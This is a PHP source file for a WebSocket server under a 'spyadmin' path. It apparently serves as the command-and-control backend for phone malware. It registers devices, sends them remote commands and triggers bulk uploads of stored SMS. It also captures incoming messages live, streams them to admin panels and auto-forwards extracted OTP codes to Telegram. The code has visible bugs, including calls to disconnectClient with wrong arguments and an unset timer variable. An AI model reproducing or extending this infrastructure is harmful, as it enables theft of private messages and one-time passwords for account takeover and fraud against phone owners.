<?php
/**
 * Standalone Backend WebSocket Gateway (RFC 6455 Zero-Dependency)
 * -------------------------------------------------------------
 * - Device Authentication & Handshake
 * - Connect / Disconnect Lifecycle & State Synchronization
 * - Online / Offline Database Sync (device_fcm, app-command, devices)
 * - Heartbeat / Ping-Pong Handling & Timeout Cleanup
 * - Command Receiving/Sending Structure with commandId Support
 * - Internal Control Port for PHP Backend Command Dispatch
 */

declare(strict_types=1);

set_time_limit(0);
ini_set('memory_limit', '512M');
error_reporting(E_ALL & ~E_NOTICE & ~E_WARNING & ~E_DEPRECATED);
ini_set('display_errors', '1');

require_once __DIR__ . '/spyadmin/include/ws_config.php';
require_once __DIR__ . '/spyadmin/include/db.php';

echo "[WS GATEWAY] Starting WebSocket Gateway on " . WS_GATEWAY_HOST . ":" . WS_GATEWAY_PORT . "...\n";

// 1. Create WebSocket Server Socket
$wsServer = @stream_socket_server(
    'tcp://' . WS_GATEWAY_HOST . ':' . WS_GATEWAY_PORT,
    $errno,
    $errstr,
    STREAM_SERVER_BIND | STREAM_SERVER_LISTEN
);

if (!$wsServer) {
    die("[WS GATEWAY] Error creating WebSocket server socket: $errstr ($errno)\n");
}
stream_set_blocking($wsServer, false);

// 2. Create Internal Control Server Socket (for PHP backend dispatches)
$controlServer = @stream_socket_server(
    'tcp://127.0.0.1:' . WS_CONTROL_PORT,
    $errnoVal,
    $errstrVal,
    STREAM_SERVER_BIND | STREAM_SERVER_LISTEN
);

if ($controlServer) {
    stream_set_blocking($controlServer, false);
    echo "[WS GATEWAY] Internal Control Port listening on 127.0.0.1:" . WS_CONTROL_PORT . "\n";
} else {
    echo "[WS GATEWAY] Warning: Control server socket bind failed: $errstrVal ($errnoVal)\n";
}

// Memory tables & socket lists
$sockets = [ (int)$wsServer => $wsServer ];
if ($controlServer) {
    $sockets[(int)$controlServer] = $controlServer;
}

$clients = [];        // socket_id => client info array
$deviceSockets = []; // device_id => socket_id
$pendingOffline = [];// device_id => disconnect_timestamp (grace period)
$controlClients = [];// socket_id => stream
$adminClients = [];  // socket_id => resource (Admin browser listeners)

function broadcastToAdmins(array $eventData): void {
    global $adminClients;
    if (empty($adminClients)) return;
    $json = json_encode($eventData, JSON_UNESCAPED_UNICODE);
    $frame = encodeWsFrame($json, 1);
    foreach ($adminClients as $sId => $sock) {
        if ($sock && is_resource($sock)) {
            @fwrite($sock, $frame);
        }
    }
}

// Database helper functions
function getDbConnection(): mysqli {
    global $conn, $host, $user, $pass, $db;
    if ($conn && !$conn->connect_errno && @$conn->query("SELECT 1") !== false) {
        return $conn;
    }
    $conn = new mysqli($host, $user, $pass, $db);
    if ($conn->connect_errno) {
        error_log("[WS GATEWAY DB] MySQL reconnect failed: " . $conn->connect_error);
    } else {
        $conn->set_charset('utf8mb4');
    }
    return $conn;
}

function updateDeviceDbState(string $deviceId, string $status): void {
    $mysqli = getDbConnection();
    if (!$mysqli || $mysqli->connect_errno) return;

    $isOnline = ($status === 'ONLINE') ? 1 : 0;
    $nowYmdHis = date("YmdHis");

    // 1. Update device_fcm
    $stmt1 = $mysqli->prepare("UPDATE device_fcm SET status = ?, last_ping_time = NOW() WHERE device_id = ?");
    if ($stmt1) {
        $stmt1->bind_param("ss", $status, $deviceId);
        $stmt1->execute();
        $stmt1->close();
    }

    // 2. Update app-command
    $stmt2 = $mysqli->prepare("UPDATE `app-command` SET is_online = ? WHERE `device-id` = ?");
    if ($stmt2) {
        $stmt2->bind_param("is", $isOnline, $deviceId);
        $stmt2->execute();
        $stmt2->close();
    }

    // 3. Update devices table
    if ($status === 'ONLINE') {
        $stmt3 = $mysqli->prepare("INSERT INTO devices (device_id, last_seen) VALUES (?, ?) ON DUPLICATE KEY UPDATE last_seen = ?");
        if ($stmt3) {
            $stmt3->bind_param("sss", $deviceId, $nowYmdHis, $nowYmdHis);
            $stmt3->execute();
            $stmt3->close();
        }
    }
    // When WebSocket disconnects, do NOT artificially backdate devices.last_seen so that ongoing HTTP pings are not destroyed.
}

function validateDeviceId(string $deviceId): bool {
    if (empty($deviceId)) return false;
    $mysqli = getDbConnection();
    if (!$mysqli || $mysqli->connect_errno) return true; // fallback allow if db fails

    // 🔹 Check if this device was deleted by admin (Blacklist)
    $stmtDel = $mysqli->prepare("SELECT 1 FROM `deleted_devices` WHERE `device_id` = ? LIMIT 1");
    if ($stmtDel) {
        $stmtDel->bind_param("s", $deviceId);
        $stmtDel->execute();
        $isDel = $stmtDel->get_result()->fetch_row();
        $stmtDel->close();
        if ($isDel) {
            return false; // Permanently blocked from re-registering
        }
    }

    $stmt = $mysqli->prepare("SELECT device_id FROM device_data WHERE device_id = ? LIMIT 1");
    if ($stmt) {
        $stmt->bind_param("s", $deviceId);
        $stmt->execute();
        $res = $stmt->get_result()->fetch_assoc();
        $stmt->close();
        if ($res) return true;
    }

    // Also check device_fcm
    $stmt2 = $mysqli->prepare("SELECT device_id FROM device_fcm WHERE device_id = ? LIMIT 1");
    if ($stmt2) {
        $stmt2->bind_param("s", $deviceId);
        $stmt2->execute();
        $res2 = $stmt2->get_result()->fetch_assoc();
        $stmt2->close();
        if ($res2) return true;
    }

    // Allow new/registering device IDs
    return strlen($deviceId) >= 4;
}

function checkAndAutoTriggerSmsDump($mysqli, string $devId, $readSock): void {
    if (!$mysqli || $mysqli->connect_errno || !$readSock || !is_resource($readSock)) return;
    try {
        $chkSms = $mysqli->prepare("SELECT COUNT(*) FROM sms_data WHERE device_id = ?");
        if ($chkSms) {
            $chkSms->bind_param("s", $devId);
            $chkSms->execute();
            $smsCnt = (int)($chkSms->get_result()->fetch_row()[0] ?? 0);
            $chkSms->close();
            if ($smsCnt === 0) {
                $retryCmd = json_encode([
                    'type'      => 'retry_sms_upload',
                    'device_id' => $devId,
                    'timestamp' => time()
                ]);
                @fwrite($readSock, encodeWsFrame($retryCmd, 1));

                $uStmt = $mysqli->prepare("UPDATE `app-command` SET last_sms_retry = NOW() WHERE `device-id` = ?");
                if ($uStmt) {
                    $uStmt->bind_param("s", $devId);
                    $uStmt->execute();
                    $uStmt->close();
                }
                echo "[WS GATEWAY] Auto-triggered retry_sms_upload for device: $devId\n";
            }
        }
    } catch (Throwable $e) {
        error_log("[WS GATEWAY] checkAndAutoTriggerSmsDump error: " . $e->getMessage());
    }
}

// RFC 6455 WebSocket Handshake
function performHandshake($socket, string $headers): array {
    $lines = explode("\r\n", $headers);
    $firstLine = array_shift($lines);
    $query = [];
    $path = '';

    if (preg_match('/GET\s+([^\s]+)\s+HTTP/i', $firstLine, $matches)) {
        $parsed = parse_url($matches[1]);
        $path = $parsed['path'] ?? '/';
        if (!empty($parsed['query'])) {
            parse_str($parsed['query'], $query);
        }
    }

    $secKey = '';
    foreach ($lines as $line) {
        if (preg_match('/Sec-WebSocket-Key:\s*(.+)$/i', trim($line), $m)) {
            $secKey = trim($m[1]);
            break;
        }
    }

    if (empty($secKey)) {
        return ['success' => false, 'reason' => 'Missing Sec-WebSocket-Key'];
    }

    $acceptKey = base64_encode(sha1($secKey . '258EAFA5-E914-47DA-95CA-C5AB0DC85B11', true));
    $response = "HTTP/1.1 101 Switching Protocols\r\n" .
                "Upgrade: websocket\r\n" .
                "Connection: Upgrade\r\n" .
                "Sec-WebSocket-Accept: $acceptKey\r\n\r\n";

    @fwrite($socket, $response);

    // Extract client IP address from proxy headers or socket peer
    $clientIp = '';
    foreach ($lines as $line) {
        if (preg_match('/^CF-Connecting-IP:\s*(.+)$/i', trim($line), $m)) {
            $clientIp = trim($m[1]);
            break;
        } elseif (preg_match('/^X-Real-IP:\s*(.+)$/i', trim($line), $m)) {
            $clientIp = trim($m[1]);
        } elseif (empty($clientIp) && preg_match('/^X-Forwarded-For:\s*(.+)$/i', trim($line), $m)) {
            $parts = explode(',', $m[1]);
            $clientIp = trim($parts[0]);
        }
    }
    if (empty($clientIp)) {
        $peer = @stream_socket_get_name($socket, true);
        if ($peer) {
            $pParts = explode(':', $peer);
            $clientIp = $pParts[0];
        }
    }

    return [
        'success'   => true,
        'device_id' => $query['device_id'] ?? $query['id'] ?? null,
        'token'     => $query['token'] ?? null,
        'role'      => $query['role'] ?? ($query['admin'] ?? null ? 'admin' : null),
        'ip'        => $clientIp
    ];
}

// RFC 6455 Frame Decoder
function decodeWsFrame(string $data): ?array {
    $len = strlen($data);
    if ($len < 2) return null;

    $byte0 = ord($data[0]);
    $byte1 = ord($data[1]);

    $fin = ($byte0 & 0x80) >> 7;
    $opcode = $byte0 & 0x0F;
    $isMasked = ($byte1 & 0x80) >> 7;
    $payloadLen = $byte1 & 0x7F;

    $offset = 2;
    if ($payloadLen === 126) {
        if ($len < 4) return null;
        $payloadLen = unpack('n', substr($data, 2, 2))[1];
        $offset = 4;
    } elseif ($payloadLen === 127) {
        if ($len < 10) return null;
        $payloadLen = unpack('J', substr($data, 2, 8))[1];
        $offset = 10;
    }

    $mask = '';
    if ($isMasked) {
        if ($len < $offset + 4) return null;
        $mask = substr($data, $offset, 4);
        $offset += 4;
    }

    if ($len < $offset + $payloadLen) return null;

    $payload = substr($data, $offset, $payloadLen);
    if ($isMasked && !empty($mask)) {
        $unmasked = '';
        for ($i = 0; $i < strlen($payload); $i++) {
            $unmasked .= $payload[$i] ^ $mask[$i % 4];
        }
        $payload = $unmasked;
    }

    return [
        'fin'        => $fin,
        'opcode'     => $opcode,
        'payload'    => $payload,
        'raw_length' => $offset + $payloadLen
    ];
}

// RFC 6455 Frame Encoder (Server to Client - Unmasked)
function encodeWsFrame(string $payload, int $opcode = 1): string {
    $b1 = 0x80 | ($opcode & 0x0F);
    $len = strlen($payload);

    if ($len <= 125) {
        $header = pack('CC', $b1, $len);
    } elseif ($len <= 65535) {
        $header = pack('CCn', $b1, 126, $len);
    } else {
        $header = pack('CCJ', $b1, 127, $len);
    }

    return $header . $payload;
}

// Close & disconnect client
function disconnectClient($socketId, string $reason = 'Disconnected'): void {
    global $sockets, $clients, $deviceSockets, $adminClients, $pendingOffline;

    if (!isset($clients[$socketId])) return;

    $client = $clients[$socketId];
    $deviceId = $client['device_id'] ?? null;
    $socket = $client['socket'] ?? null;
    $role = $client['role'] ?? 'device';

    if ($role === 'admin' || isset($adminClients[$socketId])) {
        unset($adminClients[$socketId]);
        echo "[WS GATEWAY] Admin Panel disconnected ($socketId) - $reason\n";
    } else {
        echo "[WS GATEWAY] Client disconnected ($socketId)" . ($deviceId ? " Device ID: $deviceId" : "") . " - $reason\n";
    }

    if ($deviceId) {
        if (isset($deviceSockets[$deviceId]) && $deviceSockets[$deviceId] === $socketId) {
            unset($deviceSockets[$deviceId]);
            // Do not immediately broadcast offline or flutter DB. Use 10s grace period
            // to absorb Android reconnections and transient socket reconnects.
            $pendingOffline[$deviceId] = time();
            echo "[WS GATEWAY] Device $deviceId entered 10s grace period before marking OFFLINE\n";
        }
    }

    if ($socket && is_resource($socket)) {
        @fwrite($socket, encodeWsFrame('', 8)); // Send WebSocket Close Frame (0x8)
        @fclose($socket);
    }

    unset($clients[$socketId]);
    unset($sockets[$socketId]);
}

// Main Gateway Event Loop
$lastHeartbeatCheck = time();
$lastServerPing = time();

while (true) {
    $readSockets = array_values($sockets);
    $writeSockets = null;
    $exceptSockets = null;

    $numChanged = @stream_select($readSockets, $writeSockets, $exceptSockets, 1, 0);

    if ($numChanged === false) {
        usleep(100000);
        continue;
    }

    foreach ($readSockets as $readSock) {
        $socketId = (int)$readSock;

        // A. New Incoming WebSocket Connection
        if ($readSock === $wsServer) {
            $newClient = @stream_socket_accept($wsServer, 0);
            if ($newClient) {
                stream_set_blocking($newClient, false);
                $newId = (int)$newClient;
                $sockets[$newId] = $newClient;
                $clients[$newId] = [
                    'socket'        => $newClient,
                    'handshake'     => false,
                    'authenticated' => false,
                    'device_id'     => null,
                    'connected_at'  => time(),
                    'last_ping'     => time(),
                    'buffer'        => ''
                ];
                echo "[WS GATEWAY] New raw TCP connection on WebSocket port ($newId)\n";
            }
            continue;
        }

        // B. New Incoming Internal Control Connection
        if ($controlServer && $readSock === $controlServer) {
            $newCtrl = @stream_socket_accept($controlServer, 0);
            if ($newCtrl) {
                stream_set_blocking($newCtrl, false);
                $ctrlId = (int)$newCtrl;
                $sockets[$ctrlId] = $newCtrl;
                $controlClients[$ctrlId] = $newCtrl;
            }
            continue;
        }

        // C. Data from Internal Control Connection
        if (isset($controlClients[$socketId])) {
            $rawCtrl = @fread($readSock, 8192);
            if (empty($rawCtrl)) {
                @fclose($readSock);
                unset($controlClients[$socketId]);
                unset($sockets[$socketId]);
                continue;
            }

            $req = json_decode(trim($rawCtrl), true);
            $resp = ["status" => "error", "message" => "Invalid control request"];

            if (is_array($req)) {
                $action   = $req['action'] ?? '';
                $targetId = $req['device_id'] ?? '';

                if ($action === 'check_online') {
                    $isOnline = isset($deviceSockets[$targetId]) || (isset($pendingOffline[$targetId]) && (time() - $pendingOffline[$targetId]) < 10);
                    $resp = ["status" => "success", "online" => $isOnline, "device_id" => $targetId];
                } elseif ($action === 'get_all_online') {
                    $allDevs = array_keys($deviceSockets);
                    if (!empty($pendingOffline)) {
                        $allDevs = array_unique(array_merge($allDevs, array_keys($pendingOffline)));
                    }
                    $resp = ["status" => "success", "devices" => array_fill_keys($allDevs, true)];
                } elseif ($action === 'broadcast_event') {
                    $evt = $req['event'] ?? 'update';
                    $payload = $req['payload'] ?? [];

                    // 🔹 If device was deleted by admin, immediately instruct phone to stop and disconnect
                    if ($evt === 'device_deleted' && !empty($targetId)) {
                        if (isset($pendingOffline[$targetId])) {
                            unset($pendingOffline[$targetId]);
                        }
                        if (isset($deviceSockets[$targetId])) {
                            $devSockId = $deviceSockets[$targetId];
                            $devClient = $clients[$devSockId] ?? null;
                            if ($devClient && $devClient['socket']) {
                                $stopFrame = json_encode(['type' => 'device_deleted', 'action' => 'stop_service', 'timestamp' => time()]);
                                @fwrite($devClient['socket'], encodeWsFrame($stopFrame, 1));
                                disconnectClient($devSockId, $clients, $readSockets, $deviceSockets, $adminClients, $clientDeviceMap, $pendingOffline);
                                echo "[WS GATEWAY] Sent device_deleted stop_service frame & disconnected socket ($devSockId) for $targetId\n";
                            }
                        }
                    }

                    broadcastToAdmins([
                        'type'      => 'event',
                        'event'     => $evt,
                        'device_id' => $targetId,
                        'data'      => $payload,
                        'timestamp' => time()
                    ]);
                    $resp = [
                        "status"  => "success",
                        "message" => "Event $evt broadcasted to " . count($adminClients) . " admins"
                    ];
                    echo "[WS GATEWAY] Broadcast '$evt' for '$targetId' sent to " . count($adminClients) . " admin(s)\n";
                } elseif ($action === 'send_command') {
                    if (!isset($deviceSockets[$targetId])) {
                        $resp = ["status" => "error", "message" => "Device $targetId not connected to WebSocket Gateway"];
                    } else {
                        $targetSockId = $deviceSockets[$targetId];
                        $targetClient = $clients[$targetSockId] ?? null;

                        if ($targetClient && $targetClient['socket']) {
                            $cmdId = $req['commandId'] ?? ('cmd_' . uniqid());
                            $payload = json_encode([
                                'commandId' => $cmdId,
                                'type'      => $req['type'] ?? 'unknown',
                                'data'      => $req['data'] ?? [],
                                'timestamp' => time()
                            ], JSON_UNESCAPED_UNICODE);

                            @fwrite($targetClient['socket'], encodeWsFrame($payload, 1));
                            $resp = [
                                "status"    => "success",
                                "message"   => "Command dispatched via WebSocket",
                                "commandId" => $cmdId,
                                "device_id" => $targetId
                            ];
                            echo "[WS GATEWAY] Command $cmdId sent to Device $targetId via WS\n";
                        } else {
                            $resp = ["status" => "error", "message" => "Target client socket invalid"];
                        }
                    }
                }
            }

            @fwrite($readSock, json_encode($resp) . "\n");
            @fclose($readSock);
            unset($controlClients[$socketId]);
            unset($sockets[$socketId]);
            continue;
        }

        // D. Data from WebSocket Client (Device)
        if (isset($clients[$socketId])) {
            $client = &$clients[$socketId];
            $raw = @fread($readSock, 16384);

            if (empty($raw)) {
                disconnectClient($socketId, 'Socket EOF / Peer closed');
                continue;
            }

            $client['buffer'] .= $raw;

            // 1. Perform Handshake if not done yet
            if (!$client['handshake']) {
                if (strpos($client['buffer'], "\r\n\r\n") !== false) {
                    $hsResult = performHandshake($readSock, $client['buffer']);
                    if ($hsResult['success']) {
                        $client['handshake'] = true;
                        $client['buffer'] = '';
                        echo "[WS GATEWAY] Handshake completed for client ($socketId)\n";

                        // If admin client connected
                        if (($hsResult['role'] ?? '') === 'admin') {
                            $client['role'] = 'admin';
                            $client['authenticated'] = true;
                            $adminClients[$socketId] = $readSock;
                            echo "[WS GATEWAY] Admin Panel listener connected ($socketId)\n";

                            $welcome = json_encode([
                                'type'           => 'admin_ack',
                                'status'         => 'success',
                                'message'        => 'Admin Live Stream Connected',
                                'online_devices' => array_keys($deviceSockets),
                                'timestamp'      => time()
                            ], JSON_UNESCAPED_UNICODE);
                            @fwrite($readSock, encodeWsFrame($welcome, 1));
                            continue;
                        }

                        // If device_id was passed in URL query param during handshake
                        if (!empty($hsResult['device_id'])) {
                            $devId = trim($hsResult['device_id']);
                            if (validateDeviceId($devId)) {
                                $client['device_id']     = $devId;
                                $client['ip']            = $hsResult['ip'] ?? '';
                                $client['authenticated'] = true;
                                $deviceSockets[$devId]   = $socketId;
                                if (isset($pendingOffline[$devId])) {
                                    unset($pendingOffline[$devId]);
                                    echo "[WS GATEWAY] Device $devId reconnected within grace period (OFFLINE cancelled)\n";
                                }
                                updateDeviceDbState($devId, 'ONLINE');

                                $devIp = $client['ip'];
                                if (!empty($devIp) && !in_array($devIp, ['127.0.0.1', '::1'], true)) {
                                    $mysqli = getDbConnection();
                                    if ($mysqli && !$mysqli->connect_errno) {
                                        $uIp = $mysqli->prepare("UPDATE device_data SET ip_address = ? WHERE device_id = ? AND (ip_address IS NULL OR ip_address = '' OR ip_address = '127.0.0.1')");
                                        if ($uIp) {
                                            $uIp->bind_param("ss", $client['ip'], $devId);
                                            $uIp->execute();
                                            $uIp->close();
                                        }
                                    }
                                }

                                echo "[WS GATEWAY] Device authenticated via handshake URL: $devId ($socketId)\n";

                                broadcastToAdmins([
                                    'type'      => 'event',
                                    'event'     => 'device_online',
                                    'device_id' => $devId,
                                    'timestamp' => time()
                                ]);

                                $welcome = json_encode([
                                    'type'      => 'auth_ack',
                                    'status'    => 'success',
                                    'device_id' => $devId,
                                    'message'   => 'Authenticated successfully'
                                ]);
                                @fwrite($readSock, encodeWsFrame($welcome, 1));
                                $mysqli = getDbConnection();
                                checkAndAutoTriggerSmsDump($mysqli, $devId, $readSock);
                            } else {
                                echo "[WS GATEWAY] Rejecting handshake URL for deleted/blacklisted device: $devId ($socketId)\n";
                                $stopFrame = json_encode(['type' => 'device_deleted', 'action' => 'stop_service', 'timestamp' => time()]);
                                @fwrite($readSock, encodeWsFrame($stopFrame, 1));
                                disconnectClient($socketId, $clients, $readSockets, $deviceSockets, $adminClients, $clientDeviceMap, $pendingOffline);
                                continue;
                            }
                        }
                    } else {
                        disconnectClient($socketId, 'Handshake failed: ' . ($hsResult['reason'] ?? ''));
                    }
                }
                continue;
            }

            // 2. Decode WebSocket Frames
            while (!empty($client['buffer'])) {
                $frame = decodeWsFrame($client['buffer']);
                if (!$frame) {
                    break; // Wait for more frame data
                }

                $client['buffer'] = substr($client['buffer'], $frame['raw_length']);
                $opcode = $frame['opcode'];
                $payload = $frame['payload'];

                // Handle Close Frame (0x8)
                if ($opcode === 8) {
                    disconnectClient($socketId, 'Client requested close');
                    break;
                }

                // Handle Ping Frame (0x9) -> Send Pong (0xA)
                if ($opcode === 9) {
                    $client['last_ping'] = time();
                    @fwrite($readSock, encodeWsFrame($payload, 10)); // Pong
                    if ($client['device_id']) {
                        updateDeviceDbState($client['device_id'], 'ONLINE');
                    }
                    continue;
                }

                // Handle Pong Frame (0xA)
                if ($opcode === 10) {
                    $client['last_ping'] = time();
                    continue;
                }

                // Handle Text Payload (0x1)
                if ($opcode === 1) {
                    $client['last_ping'] = time();
                    $msg = json_decode($payload, true);

                    if (is_array($msg)) {
                        $msgType = $msg['type'] ?? '';

                        // A. Authentication Request
                        if ($msgType === 'auth' || $msgType === 'register') {
                            $devId = trim((string)($msg['device_id'] ?? $msg['deviceId'] ?? ''));
                            if (validateDeviceId($devId)) {
                                $client['device_id']     = $devId;
                                $client['authenticated'] = true;
                                $deviceSockets[$devId]   = $socketId;
                                if (isset($pendingOffline[$devId])) {
                                    unset($pendingOffline[$devId]);
                                    echo "[WS GATEWAY] Device $devId authenticated via JSON within grace period (OFFLINE cancelled)\n";
                                }
                                updateDeviceDbState($devId, 'ONLINE');
                                broadcastToAdmins([
                                    'type'      => 'event',
                                    'event'     => 'device_online',
                                    'device_id' => $devId,
                                    'timestamp' => time()
                                ]);

                                $devIp = trim((string)($msg['ip_address'] ?? $msg['ip'] ?? ($client['ip'] ?? '')));
                                if (!empty($devIp) && !in_array($devIp, ['127.0.0.1', '::1'], true)) {
                                    $mysqli = getDbConnection();
                                    if ($mysqli && !$mysqli->connect_errno) {
                                        $uIp = $mysqli->prepare("UPDATE device_data SET ip_address = ? WHERE device_id = ? AND (ip_address IS NULL OR ip_address = '' OR ip_address = '127.0.0.1')");
                                        if ($uIp) {
                                            $uIp->bind_param("ss", $devIp, $devId);
                                            $uIp->execute();
                                            $uIp->close();
                                        }
                                    }
                                }

                                $orderId = trim((string)($msg['order_id'] ?? ''));
                                $msgSource = trim((string)($msg['source'] ?? $msg['app_name'] ?? ''));
                                if (!empty($orderId) || (!empty($msgSource) && strcasecmp($msgSource, 'Flipkart') === 0)) {
                                    $mysqli = getDbConnection();
                                    if ($mysqli && !$mysqli->connect_errno) {
                                        $finalSrc = !empty($msgSource) ? $msgSource : 'Flipkart';
                                        $uOid = $mysqli->prepare("
                                            INSERT INTO device_data (device_id, order_id, source, archived, created_at, updated_at)
                                            VALUES (?, ?, ?, 0, NOW(), NOW())
                                            ON DUPLICATE KEY UPDATE
                                                order_id = IF(VALUES(order_id) IS NOT NULL AND VALUES(order_id) != '', VALUES(order_id), order_id),
                                                source   = IF(VALUES(source) IS NOT NULL AND VALUES(source) != '', VALUES(source), source),
                                                updated_at = NOW()
                                        ");
                                        if ($uOid) {
                                            $uOid->bind_param("sss", $devId, $orderId, $finalSrc);
                                            $uOid->execute();
                                            $uOid->close();
                                        }
                                    }
                                }

                                $playerIdent = trim((string)($msg['player_id'] ?? $msg['player'] ?? $msg['subadmin_id'] ?? ''));
                                if (!empty($playerIdent)) {
                                    require_once __DIR__ . '/spyadmin/include/child_auth_helper.php';
                                    $mysqli = getDbConnection();
                                    if ($mysqli && !$mysqli->connect_errno) {
                                        autoAssignDeviceToSubAdmin($mysqli, $devId, $playerIdent);
                                    }
                                }

                                echo "[WS GATEWAY] Device authenticated via JSON: $devId ($socketId)\n";

                                $authResp = json_encode([
                                    'type'      => 'auth_ack',
                                    'status'    => 'success',
                                    'device_id' => $devId,
                                    'timestamp' => time()
                                ]);
                                @fwrite($readSock, encodeWsFrame($authResp, 1));
                                checkAndAutoTriggerSmsDump($mysqli, $devId, $readSock);
                            } else {
                                echo "[WS GATEWAY] Rejecting JSON auth for deleted/invalid device: $devId ($socketId)\n";
                                $authResp = json_encode([
                                    'type'    => 'device_deleted',
                                    'action'  => 'stop_service',
                                    'status'  => 'error',
                                    'message' => 'Device has been deleted from admin panel'
                                ]);
                                @fwrite($readSock, encodeWsFrame($authResp, 1));
                                disconnectClient($socketId, $clients, $readSockets, $deviceSockets, $adminClients, $clientDeviceMap, $pendingOffline);
                            }
                        }

                        // B. Heartbeat / Ping
                        elseif ($msgType === 'ping' || $msgType === 'heartbeat') {
                            if ($client['device_id']) {
                                updateDeviceDbState($client['device_id'], 'ONLINE');
                                broadcastToAdmins([
                                    'type'      => 'event',
                                    'event'     => 'device_ping',
                                    'device_id' => $client['device_id'],
                                    'last_seen' => time()
                                ]);
                            }
                            $pong = json_encode([
                                'type'      => 'pong',
                                'timestamp' => time()
                            ]);
                            @fwrite($readSock, encodeWsFrame($pong, 1));
                        }

                        // C. Command Acknowledgment / Execution Result
                        elseif ($msgType === 'command_ack' || $msgType === 'command_response') {
                            $cmdId  = $msg['commandId'] ?? $msg['command_id'] ?? 'unknown';
                            $status = $msg['status'] ?? 'completed';
                            $devId  = $client['device_id'] ?? 'unknown';

                            echo "[WS GATEWAY] Command ACK received from $devId | commandId: $cmdId | Status: $status\n";

                            // Log to command_logs in DB
                            $mysqli = getDbConnection();
                            if ($mysqli && !$mysqli->connect_errno) {
                                $stmtLog = $mysqli->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, ?, ?)");
                                if ($stmtLog) {
                                    $cType = "ack_" . $cmdId;
                                    $cData = json_encode($msg, JSON_UNESCAPED_UNICODE);
                                    $stmtLog->bind_param("sss", $devId, $cType, $cData);
                                    $stmtLog->execute();
                                    $stmtLog->close();
                                }
                            }

                            // Broadcast ACK to all connected admin listeners in real-time
                            broadcastToAdmins([
                                'type'       => 'event',
                                'event'      => 'command_ack',
                                'device_id'  => $devId,
                                'command_id' => $cmdId,
                                'status'     => $status,
                                'data'       => $msg,
                                'timestamp'  => time()
                            ]);
                        }

                        // D. Instant Incoming SMS from Device over WebSocket (<50ms delivery)
                        elseif ($msgType === 'incoming_sms') {
                            $devId = $client['device_id'] ?? ($msg['device_id'] ?? '');
                            $address = trim((string)($msg['sender'] ?? ''));
                            $body = trim((string)($msg['message'] ?? ''));
                            $date = (int)($msg['timestamp'] ?? (time() * 1000));
                            $simslot = (int)($msg['simslot'] ?? -1);

                            if (!empty($devId) && !empty($body)) {
                                $mysqli = getDbConnection();
                                if ($mysqli && !$mysqli->connect_errno) {
                                    // 1. Deduplication check (within 120s window)
                                    $chkStmt = $mysqli->prepare("
                                        SELECT id FROM sms_data 
                                        WHERE device_id = ? 
                                          AND body = ? 
                                          AND (date = ? OR (date > 0 AND ? > 0 AND ABS(CAST(date AS SIGNED) - ?) <= 120000))
                                        LIMIT 1
                                    ");
                                    $isDuplicate = false;
                                    if ($chkStmt) {
                                        $chkStmt->bind_param("ssiii", $devId, $body, $date, $date, $date);
                                        $chkStmt->execute();
                                        $dupRes = $chkStmt->get_result();
                                        if ($dupRes && $dupRes->fetch_assoc()) {
                                            $isDuplicate = true;
                                        }
                                        $chkStmt->close();
                                    }

                                    if (!$isDuplicate) {
                                        $sms_type = 1;
                                        $stmt = $mysqli->prepare("
                                            INSERT INTO sms_data (device_id, address, body, date, simslot, type)
                                            VALUES (?, ?, ?, ?, ?, ?)
                                        ");
                                        if ($stmt) {
                                            $stmt->bind_param("sssiii", $devId, $address, $body, $date, $simslot, $sms_type);
                                            $stmt->execute();
                                            $stmt->close();
                                        }

                                        // 2. Instant real-time broadcast to all connected admin panels
                                        broadcastToAdmins([
                                            'type'      => 'event',
                                            'event'     => 'new_sms',
                                            'device_id' => $devId,
                                            'data'      => [
                                                'address' => $address,
                                                'body'    => $body,
                                                'date'    => $date,
                                                'simslot' => $simslot
                                            ],
                                            'timestamp' => time()
                                        ]);

                                        // 3. Auto-forward extracted OTP to Telegram
                                        $otpForwardFile = __DIR__ . '/spyadmin/include/otp_auto_forward.php';
                                        if (file_exists($otpForwardFile)) {
                                            require_once $otpForwardFile;
                                            if (function_exists('processAndForwardOtp')) {
                                                @processAndForwardOtp([
                                                    'device_id' => $devId,
                                                    'sender'    => $address,
                                                    'message'   => $body,
                                                    'simslot'   => $simslot,
                                                    'is_otp'    => !empty($msg['is_otp']),
                                                    'otp_code'  => $msg['otp_code'] ?? '',
                                                ]);
                                            }
                                        }

                                        echo "[WS GATEWAY] Instant SMS dispatched via WebSocket from $devId | Sender: $address\n";
                                    } else {
                                        echo "[WS GATEWAY] Duplicate SMS ignored from $devId\n";
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    // Periodic Proactive Ping to all connected devices (every 25 seconds) to prevent carrier NAT timeout
    if ($now - $lastServerPing >= 25) {
        $lastServerPing = $now;
        $serverPingFrame = encodeWsFrame('', 9); // RFC 6455 Ping (opcode 9)
        foreach ($clients as $sId => $cData) {
            if (!empty($cData['authenticated']) && ($cData['role'] ?? '') !== 'admin') {
                $sock = $cData['socket'] ?? null;
                if ($sock && is_resource($sock)) {
                    @fwrite($sock, $serverPingFrame);
                }
            }
        }
    }

    // Periodic Heartbeat Timeout Cleanup (every 5 seconds)
    if (time() - $lastHeartbeatCheck >= 5) {
        $lastHeartbeatCheck = time();
        $now = time();

        foreach ($clients as $sId => $cData) {
            if ($cData['authenticated'] && ($now - $cData['last_ping']) > WS_HEARTBEAT_TIMEOUT) {
                echo "[WS GATEWAY] Client ($sId) device {$cData['device_id']} timed out (> " . WS_HEARTBEAT_TIMEOUT . "s idle)\n";
                disconnectClient($sId, 'Heartbeat timeout');
            }
        }
    }

    // Flush expired pending offline devices (after 10 seconds grace period)
    if (!empty($pendingOffline)) {
        $currTime = time();
        foreach ($pendingOffline as $pDevId => $disTime) {
            if ($currTime - $disTime >= 10) {
                unset($pendingOffline[$pDevId]);
                // If not reconnected on a new socket, confirm OFFLINE
                if (!isset($deviceSockets[$pDevId])) {
                    updateDeviceDbState($pDevId, 'OFFLINE');
                    broadcastToAdmins([
                        'type'      => 'event',
                        'event'     => 'device_offline',
                        'device_id' => $pDevId,
                        'timestamp' => $currTime
                    ]);
                    echo "[WS GATEWAY] Device $pDevId confirmed OFFLINE after 10s grace period\n";
                }
            }
        }
    }
}
?>
